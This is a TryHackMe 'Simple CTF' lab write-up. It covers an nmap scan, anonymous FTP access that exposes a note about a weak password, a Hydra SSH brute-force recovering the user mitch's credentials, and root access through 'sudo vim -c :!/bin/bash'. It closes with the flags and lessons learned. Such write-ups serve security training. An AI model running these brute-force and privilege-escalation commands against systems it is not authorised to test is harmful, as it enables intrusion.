# Simple CTF — TryHackMe

**Difficulty:** Easy
**Category:** Linux / Web / FTP / Privilege Escalation
**Date:** 14/12/2026
**Status:** ✅ Completed

---

## 📋 Table of Contents

- [Reconnaissance](#reconnaissance)
- [Enumeration](#enumeration)
- [Exploitation](#exploitation)
- [Privilege Escalation](#privilege-escalation)
- [Flags](#flags)
- [Lessons Learned](#lessons-learned)

---

## 🔍 Reconnaissance

> Goal: identify the attack surface of the machine.

```bash
nmap -sC -sV -oN nmap/initial <THM_IP_MACHINE>
```

**Open ports found:**

| Port | Service | Version |
|------|---------|---------|
| 21 | FTP | vsftpd 3.0.3 |
| 80 | HTTP | Apache 2.4.18 (Ubuntu) |
| 2222 | SSH | OpenSSH 7.2p2 Ubuntu |

**Initial observations:**
- FTP allows anonymous login
- Web server returning Apache default page — `robots.txt` references `/openemr-5_0_1_3`
- SSH running on a non-standard port (2222)

---

## 📡 Enumeration

### FTP — Anonymous Access

```bash
ftp <THM_IP_MACHINE>
# Name: anonymous
# Password: (blank)
```

Inside `/pub`, a file was found and downloaded:

```bash
cd pub
get ForMitch.txt
```

**Content:**

```
Dammit man... you'te the worst dev i've seen. You set the same pass for the
system user, and the password is so weak... i cracked it in seconds.
Gosh... what a mess!
```

This pointed to a system user named **mitch** with a weak password.

### Web — Directory Enumeration

```bash
gobuster dir -u http://<THM_IP_MACHINE> -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,txt,html -o gobuster.txt
```

**Relevant findings:**

| Directory | Status |
|-----------|--------|
| `/robots.txt` | 200 → default CUPS template, references `/openemr-5_0_1_3` (not present, 404 — red herring) |
| `/simple` | 200 → CMS Made Simple installation |

The `/openemr-5_0_1_3` path listed in `robots.txt` returned a 404 and was discarded as a distractor.

### Password Brute-force

With the username `mitch` as a candidate, brute-forced the SSH service:

```bash
hydra -l mitch -P /usr/share/wordlists/rockyou.txt ssh://<THM_IP_MACHINE> -s 2222
```

**Credentials found:**

- **Username:** `mitch`
- **Password:** `secret`

---

## 💥 Exploitation

> Goal: gain initial access to the machine.

**Vector used:** Weak/reused credentials exposed via anonymous FTP, brute-forced against SSH (non-standard port 2222).

> Note: the intended path for this room goes through the CMS Made Simple instance at `/simple`, vulnerable to an SQL Injection (CVE-2019-9053) that leaks the admin password hash. This writeup documents the alternate path actually taken (FTP leak → Hydra brute-force), which reached the same user.

```bash
ssh mitch@<THM_IP_MACHINE> -p 2222
```

Post-login enumeration:

```bash
whoami    # mitch
id        # uid=1001(mitch) gid=1001(mitch) groups=1001(mitch)
sudo -l
```

**Result:** Shell obtained as `mitch` ✅

---

## ⬆️ Privilege Escalation

> Goal: escalate privileges to root.

`sudo -l` output:

```
User mitch may run the following commands on Machine:
    (root) NOPASSWD: /usr/bin/vim
```

`mitch` can run `vim` as root without a password. `vim` allows spawning a shell from within the editor via `:!`, which inherits root privileges from the parent `sudo` process ([GTFOBins reference](https://gtfobins.github.io/gtfobins/vim/)).

```bash
sudo vim -c ':!/bin/bash'
```

Verification:

```bash
whoami    # root
id        # uid=0(root) gid=0(root) groups=0(root)
```

**Result:** Shell obtained as `root` ✅

---

## 🚩 Flags

| Flag | Location | Value |
|------|----------|-------|
| user.txt | /home/mitch/user.txt | `G00d j0b, keep up!` |
| root.txt | /root/root.txt | `W3ll d0n3. You made it!` |

**Other users found:** `/home` also contains a second user, `sunbath` (not used in this path).

---

## 📚 Lessons Learned

1. **Anonymous FTP access is a common low-hanging fruit** — always check for anonymous login and enumerate every readable file, including informal notes left by other admins/devs
2. **`robots.txt` is not proof of existence** — a disallowed path can be a leftover default template or a deliberate distractor; always confirm before investing time in it (e.g. an HTTP request, not just trusting the file)
3. **Non-standard SSH ports don't add real security** — service enumeration via Nmap still reveals them, and weak credentials remain exploitable regardless of the port
4. **`sudo -l` is the first move after any shell** — editors, pagers, and other "harmless" binaries with NOPASSWD sudo rights are a classic and reliable privesc vector (see GTFOBins)
5. **Not every box relies on a CVE** — misconfigurations (anonymous FTP, weak passwords, permissive sudoers) are just as common in real environments as application-level vulnerabilities

---

## 🛠️ Tools Used

- `nmap`
- `ftp`
- `gobuster`
- `hydra`
- `ssh`
- [GTFOBins](https://gtfobins.github.io) (vim privesc reference)

---

*Writeup by GabrielMachado0*
